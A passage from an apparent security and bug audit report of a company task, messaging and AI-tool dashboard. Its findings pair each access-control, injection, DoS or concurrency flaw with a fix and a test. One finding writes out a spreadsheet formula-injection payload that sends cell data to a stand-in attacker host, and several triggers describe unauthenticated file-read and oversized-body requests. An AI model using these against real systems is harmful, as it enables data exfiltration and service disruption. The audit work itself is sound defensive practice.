**Verify:** Stop Redis locally with REDIS_URL set: /api/health/live stays 200 while diagnostics report degraded.

**Adversarial check:** confirmed — main.py:1066-1075 returns 503 unless Redis, the archive DB and the dispatcher are all healthy, and render.yaml:8 health-checks that path. The DB pings go through run_in_threadpool, so a saturated pool or threadpool also reports unhealthy.

---

#### SEC-017 · Sessions of deactivated (rejected) users stay valid: is_active is never checked after login
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-613  
**Where:** `backend/auth.py:433` — Auth & Sessions (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/admin_router.py:268`, `backend/routers/it_tools_router.py:2801`

**Evidence**
```python
_ensure_session_not_revoked_for_user(user, issued_at)
if not allow_deleted and user.is_deleted:
    raise HTTPException(status_code=401, detail="Account has been deleted")
return user   # user.is_active never checked
# admin_router reject_user: user.is_active = False  (no revoke_user_sessions)
```
**Trigger:** An admin uses POST /api/admin/reject-user/ID on an already-active employee (no pending-only check). is_active becomes False, but no revoke_user_sessions call is made. The employee's existing 30-day session token, and any 24h usage ticket, keep working for /extension/credential and every other route.

**Impact:** Breaks the invariant 'an inactive account has no access'. login() refuses inactive users, but every request after login only checks is_deleted, so access is cut off only by the paths that remember to call revoke_user_sessions.

**Fix:** In resolve_session_user, reject a user with is_active False the same way as is_deleted (with an allow_inactive flag if a route needs it). Also call revoke_user_sessions in reject_user.

**Verify:** Test: log in, set is_active=False directly, GET /api/auth/me -> expect 401.

**Adversarial check:** confirmed — resolve_session_user (auth.py:409-436) checks only is_deleted, and the only is_active check is at login (auth_router.py:892). reject_user (admin_router.py:268) sets is_active=False on any non-deleted user and never revokes sessions.

---

#### SEC-025 · Balance endpoints let any user overwrite any company account's credit balance via credential_id
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-639  
**Where:** `backend/routers/it_tools_router.py:3473` — IT Tools Vault & Extension Sessions (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/it_tools_router.py:3523`, `backend/routers/it_tools_router.py:3627`, `backend/routers/it_tools_router.py:3665`, `backend/routers/it_tools_router.py:3704`, `backend/routers/it_tools_router.py:3741`, `backend/routers/suno_balance_router.py:73`, `backend/routers/epidemicsound_balance_router.py:68`

**Evidence**
```python
credential, resolution = resolve_balance_account(
    db, tool_id=tool.id, user_id=user.id, explicit_credential_id=explicit_credential_id, ...
    fallback=lambda credential_id: _resolve_usage_event_credential(... explicit_credential_id=credential_id))
```
**Trigger:** An authenticated user POSTs /api/it-tools/extension/kling/balance with tool_slug kling, credential_id set to any company account id, and a forged data object. resolve_balance_account treats a positive explicit id as resolution 'explicit' and records the snapshot against that account.

**Impact:** Breaks the integrity of the 'credits left' and renewal data: a user can make any company account look full or empty, which misleads admins' top-up and renewal decisions. Unlike tool_subscription_router, which has _may_update, the balance path has no 'is this an account you launched' guard.

**Fix:** Reuse SEC-A01's fix (scope the explicit id to the caller's resolved credential) or apply tool_subscription_router._may_update before record_tool_balance.

**Verify:** Test: user B posts a balance with the credential_id of an account assigned only to A -> no snapshot written for A's account.

**Adversarial check:** confirmed — tool_balance.py:314-315 trusts any positive explicit id, and _resolve_usage_event_credential (it_tools_router.py:1199-1210) checks only that the credential belongs to the same tool, not that it is the caller seat.

---

#### SEC-027 · Flow asset upload lets any ticketed user overwrite any generation mirrored video or image
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-639  
**Where:** `backend/providers/flow/asset_upload.py:110` — Provider Capture APIs (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/providers/flow/asset_upload.py:117`, `backend/providers/flow/asset_upload.py:143`

**Evidence**
```python
_actor(request, db, usage_ticket, extension_ticket)   # result discarded
...
generation = db.query(FlowGeneration).filter(FlowGeneration.provider == PROVIDER, FlowGeneration.primary_media_id == media_id[:160], ...).first()
...
generation.mirrored_asset_key = key
generation.asset_mirror_status = "mirrored"
```
**Trigger:** Employee A, holding a Flow usage ticket, POSTs /api/providers/flow/capture/assets/<employee B media id> with kind=video and file=other.mp4 (video/mp4). B card now shows A file, even if B asset was already mirrored correctly.

**Impact:** IDOR on write. Invariant broken: a generation file comes from its owner browser. Evidence behind Flow cards and reports can be replaced, and the content type comes from the client.

**Fix:** Keep the actor that _actor returns and require generation.owner_user_id == actor.id (or admin). Accept an upload only when _broken_or_missing() is true for that kind, and sniff magic bytes instead of trusting file.content_type.

Correction from verification: Also reject image/svg+xml: KINDS checks only the image/ prefix, so SVG (active content) is accepted.

**Verify:** pytest: upload with user A ticket for user B media id returns 403; upload for an already-mirrored asset returns 409.

**Adversarial check:** confirmed — asset_upload.py:110 discards the actor, looks up the generation by media_id only (117-123), and overwrites mirrored_asset_key even when it is already mirrored.

---

#### SEC-034 · Any hod can approve tasks of every department, and hod/faculty roles come from self-declared free-text position
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-863  
**Where:** `backend/routers/tasks_router.py:1002` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/tasks_router.py:1000`, `backend/routers/tasks_router.py:1028`, `backend/routers/tasks_router.py:1188`, `backend/utils/permissions.py:20`, `backend/routers/auth_router.py:751`, `backend/routers/admin_router.py:319`, `backend/utils/permissions.py:19`, `backend/routers/auth_router.py:543`, `backend/routers/tasks_router.py:891`, `backend/routers/tasks_router.py:885-906 role_set`, `backend/routers/tasks_router.py:1002-1003 can_approve HOD branch (no department check)`, `backend/routers/tasks_router.py:1030 can_approve_stage HOD requires same department (inconsistent)` (+2 more in findings.json)

**Evidence**
```python
if "spoc" in roles and user.department == task.to_department and task.status in APPROVABLE_TASK_STATUSES:
    return True
if "hod" in roles and task.status in APPROVABLE_TASK_STATUSES:   # no department check
    return True
# permissions.resolve_roles: if "hod" in position or "head of department" in position: roles.add("hod")
```
**Trigger:** An HOD of department A calls POST /api/tasks/{id}/actions/approve on a submitted task of department B they have no part in; it is approved. Separately, a self-signup with position HOD (or any title containing the substring hod, e.g. Methodologist), once activated, gets HOD approval rights; a faculty title gets _workflow_visibility_allowed over every workflow task.

**Impact:** Breaks the department scoping enforced by can_assign and the spoc branch: cross-department approval/sign-off, and privilege obtained via a free-text profile field.

**Fix:** Add "and user.department == task.to_department" to the hod branch (as spoc/can_assign). Derive roles only from admin-set roles_json, not substring matches on position (or exact normalised titles). Show the requested position in the signup approval UI.

**Verify:** Unit test can_approve(): hod from dept A with task to_department=B returns False; resolve_roles(position=Methodologist) has no hod.

**Adversarial check:** confirmed — The hod branch at tasks_router.py:1002 has no department check, and permissions.py:18-19 grants hod on a substring match of position. Self-signup still needs admin approval, and profile changes go through an approval request.

**Merged duplicates:** SEC-039 (security-B): Profile-change approval writes the user free-text position, which silently grants faculty/hod/spo…; SEC-058 (verifier-1): HOD/faculty/SPOC roles are derived from a free-text position substring, and the HOD branch of can…

---

#### SEC-031 · Spreadsheet formula injection in XLSX exports (task report, buffer sheet, report library); CSV exporters sanitise, XLSX exporters do not
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-1236  
**Where:** `backend/routers/task_report_router.py:627` — Reports & Credit Reports (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/buffer_router.py:752`, `backend/utils/report_exports.py:173`, `backend/services/sheet_activity_service.py:309`, `backend/routers/rmw_data_export_router.py:799`, `backend/routers/rmw_data_export_router.py:897`, `backend/routers/ai_library_router.py:737`, `my-dashboard/src/components/reports/ZomatoExcelReportStudio.jsx:496`, `my-dashboard/src/components/reports/usageSpend/PeopleReportModal.jsx:122`

**Evidence**
```python
sheet.append([
    r["taskNumber"], r["title"], r["projectName"], ...
    (task.result_text or "")[:32000], (task.description or "")[:32000], ...])
# buffer_router: ws.cell(row=excel_row, column=col_idx, value=value)
# vs sheet_activity_service._csv_safe() which prefixes a quote for = + - @
```
**Trigger:** An employee creates a task titled =HYPERLINK("https://evil.example/?d="&B2,"Open") (or a buffer audio name / report cell starting with =). openpyxl stores any str starting with = as a formula; when an admin downloads /api/task-report/export and opens it in Excel the formula runs (exfiltration via HYPERLINK/WEBSERVICE, DDE prompts).

**Impact:** Breaks the invariant: exported user data is inert. Stored data from any employee executes as formulas on an admin machine.

**Fix:** Shared helper xlsx_safe(v): for str values starting with = + - @ tab CR prefix a quote (or set cell.data_type="s" / quotePrefix). Apply in task_report_router, buffer_router.export_sheet_xlsx and report_exports._write_table_sheet/_xlsx_bytes (the credit_report workbook already writes text=True cells).

Correction from verification: Note: utils/xlsx_compat.excel_safe only patches styles.xml and does no formula escaping. Name the new helper differently (e.g. xlsx_text) so nobody assumes excel_safe already covers this.

**Verify:** Test: task titled =1+1, export, load with openpyxl, assert cell.data_type == "s" and literal text.

**Adversarial check:** confirmed — task_report_router.py:627-635 appends raw user strings through openpyxl.

**Merged duplicates:** SEC-023 (security-B): Spreadsheet formula injection in RMW data export and AI Library history export; SEC-032 (frontend-B): CSV exports built in the browser don't neutralise spreadsheet formulas (prompt text from captures)

---

#### SEC-060 · Sheet Activity scope ignores the per-sheet open permission, and an Add Sheets grantee can register any spreadsheet id to read its full edit history
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-863  
**Where:** `backend/routers/sheet_activity_router.py:104` — Sheets & Sheet Activity (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/sheet_activity_router.py:104-113 (_scope = every membership)`, `backend/routers/sheet_activity_router.py:134-202 (list, summary, options, export.csv)`, `backend/services/sheets/queries.py:43-47 (visible_sheet_ids ignores can_open)`, `backend/routers/sheets_router.py:201-231 (create_sheet commits the row and a full-permission membership before polling)`, `backend/services/sheets/__init__.py:107-111 (a failed poll keeps the row)`

**Evidence**
```python
ids = visible_sheet_ids(db, viewer)
...
rows = db.query(TrackedSheet.spreadsheet_id).filter(TrackedSheet.id.in_(ids or [-1])).all()
# sheets_router: db.add(TrackedSheetMember(..., can_open=True, can_open_google=True, can_edit_settings=True)); db.commit()
```
**Trigger:** (a) An admin sets can_open=false for a member on sheet X. The member still calls GET /api/sheet-activity and /export.csv and receives every old and new cell value of X. (b) A sheets_add grantee takes the id (it appears in every shared link) of a spreadsheet the Apps Script tracks but nobody has registered, and POSTs /api/sheets {url:id}. The row is committed even though the link export fails, and Sheet Activity now shows that sheet's whole history.

**Impact:** Breaks the invariant that only people granted open on a sheet can read its contents. Content captured by the Apps Script, including sheets that are not link-shared, leaks to members whose access was revoked and to anyone with Add Sheets.

**Fix:** In _scope, keep only memberships with can_open true. In create_sheet, poll or inspect first and roll back on SheetAccessError. For non-admin adders, refuse a spreadsheet_id that already has SheetActivity rows.

**Verify:** Tests: a member with can_open=False gets an empty /api/sheet-activity result for that sheet; registering an unreadable sheet returns 400 and creates no rows.

---

#### BUG-008 · Kling event_date is stored as a UTC date for history events and server fallbacks, and the 'earliest wins' rule overwrites the extension's IST date
**Severity:** medium · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-682  
**Where:** `backend/routers/it_tools_router.py:4181` — IT Tools Vault & Extension Sessions (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/it_tools_router.py:3839`, `backend/routers/it_tools_router.py:4251-4252`, `backend/utils/credit_report/facts.py:569-571`, `browser-extension/tool-hub-autologin-updater-test/content-kling.js:2933`

**Evidence**
```python
candidate_dt = datetime.utcfromtimestamp(occurred_at_ms / 1000)
incoming_event_date = historical_occurred_at.date() if historical_occurred_at else parsed_event_date
if incoming_event_date and (... incoming_event_date < usage_event.event_date):
    usage_event.event_date = incoming_event_date
```
**Trigger:** A click at 01:30 IST on 1 Dec is stored as 2026-12-01 (the extension sends the IST date). A later history scan's occurredAt (20:00Z on 30 Nov) gives 2026-11-30, which is earlier, so event_date moves to 30 Nov. The utcnow().date() fallback has the same effect.

**Impact:** The Credit Report, usage report and Kling exports filter by event_date, which facts.py treats as an IST day. Jobs run between 00:00 and 05:30 IST move to the previous day or month, so month-end spend is wrong.

**Fix:** Derive dates in IST: (historical_occurred_at + timedelta(minutes=330)).date() and (datetime.utcnow()+IST).date(). Backfill existing rows from created_at.

**Verify:** Unit test: click event_date=2026-12-01 at 20:00Z on 30 Nov, then a history event for the same instant; event_date must stay 2026-12-01.

**Adversarial check:** confirmed — it_tools_router.py:3839 uses utcfromtimestamp().date(), and 4181-4183 keeps the earliest date. The extension sends an IST date, so events between 00:00 and 05:30 IST move back one day.

---

#### BUG-016 · Plain tasks completed via approve_task never get completed_at, so completion reports undercount
**Severity:** medium · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-1284  
**Where:** `backend/routers/tasks_router.py:6421` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/tasks_router.py:6426`, `backend/routers/tasks_router.py:6469`, `backend/routers/reports_router.py:517-524`, `backend/routers/reports_router.py:5143-5148`, `backend/routers/task_report_router.py:71-78 (coalesce workaround)`

**Evidence**
```python
task.status = TaskStatus.COMPLETED
task.workflow_stage = "approver_approved"
task.task_edit_locked = True
task.result_edit_locked = True   # completed_at never set
```
**Trigger:** Creator or designated approver approves any non-workflow task. Only workflow tasks set completed_at (_sync_task_workflow_summary:1559).

**Impact:** Invariant 'status=completed implies completed_at' broken for every plain task; reports_router tasks_completed, the daily completion series and estimation accuracy filter on completed_at IS NOT NULL and silently omit them.

**Fix:** When setting COMPLETED in approve_task: task.completed_at = task.completed_at or datetime.utcnow(); clear it when the task leaves completed. One-off backfill from task_status_history.

**Verify:** Approve a plain submitted task and assert completed_at is set; compare KPI query before/after backfill.

**Adversarial check:** confirmed — tasks_router.py:6421-6429 sets COMPLETED without setting completed_at. Only the workflow path sets it (_sync_task_workflow_summary, 1559-1560).

---

#### BUG-017 · assign/forward have no source-state guard: completed or revoked (cancelled) tasks can be reopened
**Severity:** medium · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-840  
**Where:** `backend/routers/tasks_router.py:6989` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/tasks_router.py:6917 forward permission: any hod/spoc role, any department, any status`, `backend/routers/tasks_router.py:6039-6041 assign sets ASSIGNED from any status`, `backend/state_machines/catalog.py:26-52 (cancelled declared terminal; observer only logs)`

**Evidence**
```python
if not ("super_admin" in roles or "hod" in roles or "spoc" in roles or (is_assignee and task.status == TaskStatus.APPROVED)):
    raise HTTPException(403)
...
task.status = TaskStatus.FORWARDED
```
**Trigger:** Creator revokes a task (CANCELLED). Any user with the spoc or hod role in any department POSTs /api/tasks/{id}/actions/forward: status becomes FORWARDED, notifications go out, the task is back in inboxes. Same for COMPLETED; HOD assign on a COMPLETED task resets it to ASSIGNED and leaves old assignees active.

**Impact:** Terminal states are not terminal; completed work reappears and counts shift; a SPOC from an unrelated department can redirect another department's task.

**Fix:** In forward_task and assign_task_members: if task.status in TASK_TERMINAL_STATUSES | {TaskStatus.COMPLETED}: raise 400. Scope hod/spoc forwarding to current_user.department == task.to_department. Then enable STATE_MACHINE_ENFORCE=task in staging.

**Verify:** Forward on a cancelled/completed task returns 400; SPOC from another department gets 403.

**Adversarial check:** confirmed — forward_task (tasks_router.py:6917) allows any hod or spoc for any status and department, and ensure_task_not_held only checks for a hold. assign (6039-6041) sets ASSIGNED from any status.

---

#### BUG-005 · ChatGPT capture queue and usage-event retry queue use unlocked read-modify-write on chrome.storage - concurrent events are silently lost
**Severity:** medium · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-362  
**Where:** `browser-extension/tool-hub-autologin-updater-test/background-chatgpt-capture.js:257` — Extension Capture Scripts (frontend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `browser-extension/tool-hub-autologin-updater-test/background-chatgpt-capture.js:499-509 (flush rewrites latestQueue aft…`, `browser-extension/tool-hub-autologin-updater-test/background-chatgpt-capture.js:548-560 (failure-path rewrite)`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:2738-2760 (enqueueUsageEventRetry, credit/usage ev…`, `browser-extension/tool-hub-autologin-updater-test/background-claude-cic-capture.js (no queue lock - needs verification)`

**Evidence**
```js
async function enqueueChatGptCaptureEvent(event) {
  const now = Date.now();
  const queue = await readChatGptCaptureQueue();
  queue.push({ key: event.client_event_id, event, ... });
  await writeChatGptCaptureQueue(queue);
```
**Trigger:** Two CHATGPT_CAPTURE_EVENT messages (e.g. response_completed and a title/attachment event, or events from two ChatGPT tabs) arrive within one storage round-trip: both read the same queue, each pushes its own event, the second write overwrites the first. Or a flush reads latestQueue after the upload, an enqueue writes in between, and the flush write drops the new event.

**Impact:** Invariant 'capture is lossless' (stated in the module's own design comments) is violated; usage/credit retry events in background-main.js can also be lost, under-reporting usage. Every other capture module already uses a withXQueueLock helper, so this is an inconsistency.

**Fix:** Wrap every read/modify/write of the queue in the same promise-chain mutex the other modules use, e.g.
let chatGptQueueLock = Promise.resolve();
function withChatGptQueueLock(fn){ const run = chatGptQueueLock.then(fn, fn); chatGptQueueLock = run.catch(()=>{}); return run; }
and use it in enqueueChatGptCaptureEvent, every latestQueue rewrite in flushChatGptCaptureQueue, and enqueueUsageEventRetry/flushPendingUsageEvents.

**Verify:** Node test with a fake chrome.storage whose get/set resolve after setTimeout(0): fire 50 enqueueChatGptCaptureEvent calls via Promise.all and assert the stored queue has 50 items (fails today, passes with the lock).

**Adversarial check:** confirmed — background-chatgpt-capture.js:257-268 and background-main.js:2739-2760 read, modify and write chrome.storage with awaits in between and no lock.

---

#### BUG-012 · Retrying a failed group message sends it to whichever group is open now, not its original group
**Severity:** medium · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-362  
**Where:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/messagesystem/GroupMessagePanel.jsx:2769` — Messaging UI (frontend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/messagesystem/GroupMessagePanel.jsx:1312`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/messagesystem/GroupMessagePanel.jsx:1337`, `my-dashboard/src/hooks/useMessages.js:20`

**Evidence**
```jsx
const targetGroupId = message.failedThreadId || selectedGroupIdRef.current;
if (!targetGroupId) return;
...
await sendGroupMessage(message.failedPayload);   // bound to useSendGroupMessage(selectedGroupId)
// onRollbackMessage: threadId: selectedGroupIdRef.current,
```
**Trigger:** Send a message in group A on a slow network, switch to group B while it's in flight, and let it fail (15 s timeout). The rollback stamps failedThreadId = B and appends the failed bubble to B's list. Clicking Retry posts A's message to group B. Even when failedThreadId is correct, it's computed and then ignored, because the mutation is bound to the currently selected group.

**Impact:** A message meant for group A's members is delivered to group B, which leaks confidential content. Violates 'a message is only ever sent to the thread it was written in'.

**Fix:** Pass the group id in the mutation variables: mutationFn: ({ groupId, ...p }) => groupAPI.sendMessage(groupId, p), and key the optimistic and invalidate calls on the variables' groupId. Capture the thread id at send time (const targetGroupId = selectedGroupId) and use it in onRollback. In retry, call sendGroupMessage({ groupId: targetGroupId, ...message.failedPayload }).

**Verify:** Mock groupAPI.sendMessage to reject, send in group 1, switch to group 2, click Retry: assert the call goes to groupId 1 and that the failed bubble never appears in group 2.

**Adversarial check:** confirmed — The mutation is bound to selectedGroupId (GroupMessagePanel.jsx:1312), rollback stamps selectedGroupIdRef.current (1337), and retry (2766-2773) ignores targetGroupId. A message can be posted to the wrong group audience.

---

#### PERF-004 · Activity tracker sets AuthProvider state every second, re-rendering the whole dashboard at 1 Hz
**Severity:** medium · **Confidence:** confirmed · **Category:** performance · **CWE:** CWE-1176  
**Where:** `my-dashboard/src/hooks/useActivityTracker.js:212` — Realtime, Push & Activity Hooks (frontend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `my-dashboard/src/hooks/useActivityTracker.js:369`, `my-dashboard/src/context/AuthContext.jsx:72`, `my-dashboard/src/context/AuthContext.jsx:382-393`, `my-dashboard/src/hooks/usePermissions.js:133-136`, `my-dashboard/src/pages/Dashboard.jsx:25`

**Evidence**
```js
timerIntervalRef.current = window.setInterval(tick, TICK_MS);   // 1000 ms
...
setActiveTime(Math.floor(clock.active));
setIdleTime(Math.floor(clock.idle));
// AuthContext: const activity = useActivityTracker(...); const value = { user, ..., activity };  (not memoised)
```
**Trigger:** Log in and leave the dashboard open. Every second activeTime/idleTime change in AuthProvider, value becomes a new object, and all 51 useAuth/usePermissions consumers re-render. That includes Dashboard -> Topnavbar, Leftside (opened panels stay mounted via OnceOpened) and the 4,785-line Tools.jsx while Workspace is open. Nothing reads activeTime, idleTime or awayTime from the context.

**Impact:** Constant CPU use and jank in large panels (typing in Tools forms, long capture lists), more battery drain on laptops, and every keystroke competes with a full-tree render.

**Fix:** Move the per-second counters out of React state (refs or the localStorage clock) and expose them through a separate ActivityContext or a useSyncExternalStore subscription that only a timer widget uses. Memoise the AuthContext value with useMemo, and memoise resolvePermissionSnapshot per user.

**Verify:** React DevTools Profiler, 10 s idle on /dashboard: before, about 10 commits touching Dashboard; after, 0. Add a render-count test around Leftside.

**Adversarial check:** confirmed — useActivityTracker.js:212-214 sets state every 1000 ms, and the AuthContext value (AuthContext.jsx:382-393), which includes activity, is not memoised.

---

#### PERF-002 · Silent realtime events (typing, read receipts, reactions) trigger inbox, outbox and notification refetches on every client
**Severity:** medium · **Confidence:** confirmed · **Category:** scalability · **CWE:** CWE-400  
**Where:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/InboxButton.jsx:62` — Frontend Shell & Shared UI (frontend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `my-dashboard/src/components/leftsidebar/compofleftsidebar/inbox/InboxPanel.jsx:373`, `my-dashboard/src/components/leftsidebar/compofleftsidebar/OutboxButton.jsx:66`, `my-dashboard/src/components/settingss/settingsButtons/NotificationCenter.jsx:162`, `my-dashboard/src/hooks/useBackgroundRealtimeAlerts.js:22`

**Evidence**
```jsx
onMessage: (payload) => {
  if (!payload || payload.eventType === 'group_message') return;
  scheduleUnreadRefresh();
},
// NotificationCenter: same filter, then void load();  (no debounce)
```
**Trigger:** One member types in a 50-person group. chat_typing is emitted about every 2.5 s plus a stop event, and the backend fans it out to all 49 members. Each client fires GET unread-count for inbox and outbox, refetches the full inbox list if the panel is open (limit grows with 'Load more'), and NotificationCenter refetches with no debounce. Read and delivery receipts after every message do the same.

**Impact:** Server load grows as (members x typing/receipt events) instead of with real task changes, which is a choke point at 100x chat volume. Violates 'sync-only events never cause task reloads'. useBackgroundRealtimeAlerts already defines SILENT_EVENT_TYPES; these subscribers ignore it.

**Fix:** Export one shared TASK_EVENT_TYPES / SILENT_EVENT_TYPES set (from useBackgroundRealtimeAlerts or services/api.js) and have each subscriber refresh only for task events: if (!TASK_EVENT_TYPES.has(payload.eventType)) return;. Add a debounce to NotificationCenter.

**Verify:** In the DevTools Network tab with Inbox open, have another user type in a shared group for 30 s. Today that produces repeated inbox/unread-count calls every few seconds; after the fix it should produce none.

**Adversarial check:** confirmed — InboxButton.jsx:61-66 and NotificationCenter.jsx:159-163 skip only group_message, while the backend already lists chat_typing and the receipts in SILENT_REALTIME_EVENT_TYPES (tasks_router.py:167-175). The inbox refresh is debounced; NotificationCenter is not, but it refreshes only while open.

---

#### SEC-005 · Unauthenticated read of any private R2 object via /api/files/open, /download, /download-folder, /thumbnail _(verifier changed severity from high)_
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-306  
**Where:** `backend/routers/upload.py:591` — File Upload & Storage (backend) · **Exposure:** public · **Effort:** M
**Also at:** `backend/routers/upload.py:619`, `backend/routers/upload.py:680`, `backend/routers/upload.py:709`, `backend/routers/upload.py:167`

**Evidence**
```python
@router.get("/api/files/open")
def open_file(url: Optional[str] = Query(None), path: Optional[str] = Query(None)):
    r2_key = _extract_r2_key(path, url)   # path used verbatim as bucket key
    signed_url = client.generate_presigned_url("get_object", Params={"Bucket": ..., "Key": r2_key}, ExpiresIn=600)
```
**Trigger:** Anonymous GET /api/files/open?path=task-attachments/<ts>/<name>_<ts>_<8hex>.pdf (or chatgpt-capture/..., kling-admin-uploads/..., any key) with no cookie returns 307 to a valid presigned URL. download-folder accepts many path= values and zips them.

**Impact:** Invariant: only signed-in users with access to the task or record can read its files. The bucket is private (utils/r2_storage.py docstring), but this proxy turns every key into a permanent, non-revocable bearer link: anyone who ever saw a link (ex-employees, forwarded chats, browser history, logs, Telegram reports) keeps access forever. Captured ChatGPT/Claude attachments and task attachments are exposed. No middleware in main.py adds auth.

**Fix:** Add current_user: User = Depends(get_current_user) to open_file, thumbnail_file, download_file and download_folder (the cookie session works for a href links). If header-only sessions must open links, have authenticated APIs issue short-lived HMAC-signed URLs (k, exp, sig) and verify sig and exp here. Restrict keys to known prefixes and, for task attachments, check that the caller can see the owning task.

Correction from verification: Adding Depends(get_current_user) is non-breaking for img src and a href only because the session cookie is sent same-site. Where a cross-site API host is used (e.g. the onrender API from a ritzmediaworld.in SPA), img loads rely on SameSite=None third-party cookies, which Safari and Firefox block, so thumbnails would break there. The HMAC-signed short-lived URL variant is the safer choice. Also close the open-redirect branch (SEC-046) in the same change.

**Verify:** pytest: client without cookie GET /api/files/open?path=task-attachments/x returns 401; with session returns 307. Same for /download, /download-folder, /thumbnail.

**Adversarial check:** downgraded — No auth on open/thumbnail/download/download-folder (upload.py:591-760). There is no router dependency and no middleware, and the Cloudflare worker just proxies /api/*. However, every key carries a millisecond timestamp plus uuid4().hex[:8] (32 random bits), e.g. upload.py:231, chatgpt/attachments.py:72, claude/attachments.py:75, so keys cannot be enumerated blind. Exploitation needs a previously…

---

#### SEC-026 · No request body size limit: unauthenticated endpoints parse arbitrarily large JSON (e.g. unbounded media_base64) before any check
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-770  
**Where:** `backend/providers/envato/schemas.py:178` — Provider Capture APIs (backend) · **Exposure:** public · **Effort:** M
**Also at:** `backend/providers/elevenlabs/schemas.py:90`, `backend/providers/envato/router.py:226`, `backend/providers/freepik/schemas.py:32`, `backend/main.py:773`

**Evidence**
```python
media_base64: str = Field(..., min_length=1)          # no max_length
...
if not media_bytes or len(media_bytes) > MAX_DOWNLOAD_MEDIA_BYTES:  # checked only after full parse + decode
```
**Trigger:** Several parallel anonymous POSTs to /api/providers/envato/capture/download-media, each with a 1.5 GB JSON body (or to /capture/events with 200 events each carrying a huge payload dict).

**Impact:** FastAPI reads and parses the whole body into memory, plus a base64-decoded copy, before the handler size check or any auth runs, so a few requests exhaust memory on the single instance. A Cloudflare proxy (100 MB cap) only helps if every route goes through it.

**Fix:** Add an ASGI middleware that rejects Content-Length above a per-path limit (e.g. 1 MB default, 140 MB for media push routes) and counts streamed bytes for chunked bodies. Add max_length to media_base64/audio_base64 and a size cap on event payload dicts.

**Verify:** POST a 200 MB body to /capture/download-media returns 413 before parsing and RSS stays flat.

**Adversarial check:** confirmed — envato/schemas.py:178 sets no max_length on media_base64, the size check comes after b64decode (envato/router.py:226-232), and there is no body-size middleware.

---

#### SEC-030 · Generation output URL/download endpoints only need require_user: any employee can enumerate record_id and fetch every other user AI output
**Severity:** medium · **Confidence:** likely · **Category:** security · **CWE:** CWE-639  
**Where:** `backend/routers/credit_report_router.py:466` — Reports & Credit Reports (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/credit_report_router.py:506`, `backend/routers/credit_report_router.py:491`

**Evidence**
```python
@router.get("/output/{tool}/{record_id}")
def generation_output_url(tool, record_id, db=..., _: User = Depends(require_user)):
    url = resolve_output_url(db, tool, record_id)
# sibling /chat uses require_credit_report_access
```
**Trigger:** A logged-in employee without the Usage & Spend grant loops GET /api/credit-report/output/Kling/1..N (and /download) and receives fresh signed R2 links or streamed files for every generation in the company.

**Impact:** Breaks the invariant: Usage & Spend outputs are visible only to credit_report grantees or the generation owner. Inconsistent with the gated chat-transcript sibling.

**Fix:** Use require_credit_report_access, or allow when GenerationRecord.owner_user_id == current_user.id (assistant rmw-output links keep working for grantees).

**Verify:** Test: user without credit_report grant gets 403 on another user record_id, 200 on own.

**Adversarial check:** confirmed — credit_report_router.py:466-471 and 506-511 use require_user, while the sibling /chat endpoint uses require_credit_report_access. Record ids are sequential.

---

#### BUG-018 · Realtime notifications are sent before the transaction commits
**Severity:** medium · **Confidence:** likely · **Category:** bug · **CWE:** CWE-696  
**Where:** `backend/routers/tasks_router.py:1849` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/routers/tasks_router.py:4265-4346 create_task`, `backend/routers/tasks_router.py:6486-6496 approve_task`, `backend/routers/tasks_router.py:4359-4361 rollback after notifications already sent`

**Evidence**
```python
db.add(TaskNotification(...))
...
notification_dispatcher.enqueue(user_id, {...})   # before db.commit() in every caller
```
**Trigger:** create_task enqueues task_received and keeps flushing; if the commit fails (task_number unique race, deadlock, pool saturation) it rolls back and returns 400, but recipients already got a socket event and web push for a task that does not exist. On success the client refetches the inbox on the socket event before the commit lands, gets stale data and does not refetch again.

**Impact:** Phantom notifications and stale inbox views; invariant 'notify only about committed state' broken.

**Fix:** Buffer payloads on the session (db.info.setdefault('pending_notifications', [])) and dispatch them from an after_commit session event, clearing on after_rollback. One change in create_notification fixes every caller.

**Verify:** Monkeypatch db.commit to raise after create_notification; assert the dispatcher queue is empty.

**Adversarial check:** confirmed — create_notification (tasks_router.py:1849-1860) enqueues to the dispatcher right after db.add, and callers commit afterwards (e.g. 4346, 6497).

---

#### CHK-002 · Auth treats Redis as a hard single point of failure in production: one Redis blip fails every authenticated request for 30 s
**Severity:** medium · **Confidence:** likely · **Category:** reliability · **CWE:** CWE-754  
**Where:** `backend/auth.py:158` — Auth & Sessions (backend) · **Exposure:** authenticated · **Effort:** S
